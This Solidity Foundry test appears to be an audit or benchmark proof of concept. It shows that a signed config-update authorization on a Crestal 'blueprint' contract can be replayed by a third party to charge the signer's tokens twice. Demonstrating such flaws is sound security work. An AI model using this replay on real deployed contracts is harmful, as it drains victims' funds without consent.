// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_439_L00_r1 is ExhibitHarness {
    address bob = makeAddr("bob");
    address alice = makeAddr("alice");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
    uint256 cost = 100e18;
    bytes32 projId = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
    string proposal = "ipfs://proposal";
    string url = "https://app.crestal.network";
    string cfg = "new-config-v1";

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), cost);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), cost);
        mockToken.mint(bob, 1000e18);
        vm.prank(bob);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _bobCreatesAgent() private returns (bytes32 requestID) {
        vm.prank(bob);
        requestID = blueprint.createAgentWithToken(projId, proposal, dummyAddress, url, address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupProtocol();
        bytes32 requestID = _bobCreatesAgent();

        // worker picks up the deployment
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projId, requestID);

        // Bob signs the update-config authorization
        bytes32 digest = blueprint.getRequestDeploymentDigest(projId, cfg, "app.crestal.network");
        uint256 pk = 0xB0B;
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        address bobSigner = vm.addr(pk);
        assertEq(bobSigner, bob, "signer mismatch");

        _victim(bob);
        _attacker(alice);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        uint256 bobBefore = mockToken.balanceOf(bob);

        // First (legitimate) relaying by Alice
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, requestID, cfg, sig);

        uint256 afterFirst = mockToken.balanceOf(bob);
        assertEq(bobBefore - afterFirst, cost, "first update cost wrong");

        // Exact replay of the same signature by Alice
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projId, requestID, cfg, sig);

        uint256 afterReplay = mockToken.balanceOf(bob);
        assertTrue(afterReplay < afterFirst, "replay did not charge victim again");
        assertEq(afterFirst - afterReplay, cost, "replay did not deduct update cost from victim");
    }
}
